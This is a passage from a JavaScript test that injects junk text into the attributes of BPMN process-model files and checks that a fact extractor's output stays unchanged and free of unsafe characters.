    for (const landscape of ['_sample', 'nordwind-handel', 'stadtwerke-auental']) {
      const dir = path.join(CORPUS_DIR, landscape, 'models');
      for (const entry of await readdir(dir, { recursive: true })) {
        if (entry.endsWith('.bpmn')) files.push(path.join(dir, entry));
      }
    }
    expect(files.length).toBeGreaterThan(50);
    for (const file of files) {
      const xml = await readFile(file, 'utf8');
      const dirty = xml.replace(TEXT_ATTRIBUTE, `$1$2${JUNK}"`);
      expect(dirty, file).not.toBe(xml);
      const clean = await extractFacts(xml, { modelKey: MODEL_KEY });
      const result = await extractFacts(dirty, { modelKey: MODEL_KEY });
      expectNoUnsafeCharacters(result);
      expect(result.facts, file).toEqual(clean.facts);
      expect(result.processes, file).toEqual(clean.processes);
      expect(result.messageFlows, file).toEqual(clean.messageFlows);
    }
  });
});
